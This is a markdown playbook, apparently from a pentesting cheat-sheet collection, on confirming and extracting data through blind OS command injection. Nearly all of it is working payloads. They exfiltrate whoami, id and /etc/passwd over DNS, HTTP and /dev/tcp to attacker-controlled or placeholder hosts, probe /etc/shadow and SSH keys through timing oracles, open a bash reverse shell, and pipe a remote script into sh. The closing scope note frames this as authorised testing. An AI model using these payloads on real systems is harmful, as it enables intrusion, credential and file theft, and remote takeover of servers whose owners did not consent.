# Blind & Out-of-Band Detection and Exfiltration

Most real-world command injection is **blind** — the command runs but you see no
output. This file is the full playbook for confirming and *extracting data* through
timing, out-of-band (DNS/HTTP), file-write, and boolean oracles. Foundation:
[PortSwigger — blind OS command injection](https://portswigger.net/web-security/os-command-injection)
(labs: time delays, output redirection, OOB interaction, OOB data exfil).

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## §1 — Time-based (the universal confirm)

**▸ Baseline vs delay ★.** Prove execution by making the response *slow*, compared to
an identical 0-second request.
```
‹orig›; sleep 10           vs   ‹orig›; sleep 0
‹orig› & ping -c 10 127.0.0.1 &      (no sleep? loopback ping; -c = seconds)
‹orig› & ping -n 10 127.0.0.1 &      (Windows)
‹orig›; timeout 10                   (Windows/Unix `timeout`)
```
⚑ Pick loopback (`127.0.0.1`), not an internet host — predictable timing, no
third-party traffic. Repeat 2–3× to rule out network jitter; delay should track the
count you set.

**▸ When `sleep`/`ping` are filtered.** Burn CPU/IO conditionally:
```
‹orig›; yes>/dev/null & sleep 5; kill %1
‹orig›; python3 -c 'import time;time.sleep(10)'
‹orig›; for i in $(seq 1 99999999);do :;done     (crude busy-loop)
```

### Conditional time exfil (read data with only a clock)
Make the delay depend on one byte of the answer; binary-search the byte.
```
# Is char n of whoami == 'r'?  (10s = yes)
‹orig›; if [ "$(whoami|cut -c‹n›)" = "r" ]; then sleep 10; fi

# Binary search by ASCII value (≈7 requests/char instead of 95):
‹orig›; [ $(printf %d "'$(id|cut -c‹n›)") -gt 77 ] && sleep 5
```
Automate with Burp Intruder (grep-by-response-time) or a short script; `commix
--technique=t` does this for you (`10`).

---

## §2 — Out-of-band (OOB / OAST) — the best channel when available

An injected command makes a **DNS or HTTP request to a host you control**; a hit in
your collaborator log confirms execution *and* carries data. Works even when outbound
TCP is blocked but DNS recursion resolves.

**▸ DNS confirm ★.**
```
‹orig›; nslookup ‹ID›.oast.site          ‹orig›; host ‹ID›.oast.site
‹orig›; dig ‹ID›.oast.site               ‹orig›; curl http://‹ID›.oast.site/
```
Collaborator options: **Burp Collaborator**, **interactsh** (`projectdiscovery/
interactsh`, client `interactsh-client`), self-hosted DNS logger, `dnsbin`.

**▸ DNS data exfil (output in the subdomain) ★.**
```
‹orig›; nslookup `whoami`.‹ID›.oast.site
‹orig›; nslookup $(whoami).‹ID›.oast.site
‹orig›; load=$(id|tr ' ' '-'|tr -d '\n'); nslookup $load.‹ID›.oast.site
```
⚑ DNS labels: ≤63 chars each, FQDN ≤253, case-insensitive, limited charset. **base64
or hex** the data and lowercase it so it survives:
```
‹orig›; curl $(id|base64|tr -d '='|tr 'A-Z' 'a-z').‹ID›.oast.site
```

**▸ Chunked DNS exfil for long output.** One lookup per ≤~60-char chunk; reassemble
server-side (or read the ordered labels in the collaborator).
```
‹orig›; i=1; for line in $(sed 's/.//g;q' /etc/passwd); do :; done   # illustration
‹orig›; for n in 1 2 3; do nslookup $(sed -n ${n}p /etc/passwd|base64|tr -d '=').‹ID›.oast.site; done
```

**▸ HTTP exfil (bigger payloads, request body) ★.**
```
‹orig›; curl http://‹YOUR-HOST›/?x=$(id|base64 -w0)
‹orig›; curl -X POST --data-binary @/etc/passwd http://‹YOUR-HOST›/p
‹orig›; wget --post-file=/etc/passwd http://‹YOUR-HOST›/p
‹orig›; cat /etc/passwd > /dev/tcp/‹YOUR-HOST›/80                 (bash raw socket)
```
⚑ Egress filtering: try DNS first (usually allowed), then HTTP, then raw TCP. If only
DNS leaves, do everything over DNS labels.

---

## §3 — Output-redirection oracle (blind but web-reachable)

If the host serves files from a directory you can write to, redirect command output
there and fetch it over HTTP.
```
‹orig› & whoami > /var/www/static/o.txt &        → GET https://site/o.txt
‹orig› & id > /var/www/html/.x.txt &             → GET /.x.txt
```
⚑ Pick a writable, web-served path (`/var/www/…`, the app's `static`/`uploads`/
`public` dir). Use a dotfile/random name to avoid clobbering. Clean up after
(delete the file) on real engagements.

---

## §4 — Boolean / error oracle (when even DNS is blocked)

Turn any true/false fact into an observable response difference (status code, body
length, error text, or a chained time delay).
```
‹orig›; test -r /etc/shadow && echo AAAAA            (if any output reflects)
‹orig›; [ -f /home/‹user›/.ssh/id_rsa ] && sleep 5   (combine with timing)
‹orig›; id | grep -q root && sleep 5 || sleep 0
```
Then char-walk a secret the same way as §1's conditional exfil — slow but needs only
a binary signal. Great for the "nothing comes back and no egress at all" case.

---

## §5 — Keeping a foothold alive (blind → shell)

Blind RCE can still give an interactive shell — just fire the connect-back and detach
so the HTTP request can return.
```
‹orig›; nohup bash -c 'bash -i >& /dev/tcp/‹LHOST›/‹LPORT› 0>&1' >/dev/null 2>&1 &
‹orig›; setsid sh -c 'curl http://‹YOUR-HOST›/s.sh|sh' &
```
(Full reverse/bind-shell catalog in `08` and `09`.) ⚑ Background with `&` + `nohup`/
`setsid` so the parent request completes; otherwise the app may hang/kill the child.

---

## §6 — Tooling for blind/OOB

- **Burp Collaborator** — unique OAST subdomains, DNS+HTTP+SMTP capture; pairs with
  Intruder for timing/boolean automation.
- **interactsh** (`interactsh-client`) — free self-hostable OAST; great for CLI/CI.
- **commix** `--technique=t` (time) / full OOB support — automates the char-walk.
- **Burp Intruder / Turbo Intruder** — grep-by-time or grep-by-length to script
  boolean/time extraction.

---

## Decision order (blind)

1. **Time** (`§1`) — always works, no infra. Confirm first.
2. **OOB DNS** (`§2`) — if a hit lands, switch to DNS exfil (fast, carries data).
3. **OOB HTTP / raw TCP** (`§2`) — bigger data if egress allows.
4. **Webroot redirect** (`§3`) — if a writable web path exists.
5. **Boolean** (`§4`) — last resort when nothing leaves the box.

> Keep every callback on **your own** collaborator/host, exfil only benign proof
> data (e.g. `id`, a single config line) to scope impact, and clean up any files you
> drop. Respect the program's rate limits — char-walks are request-heavy.
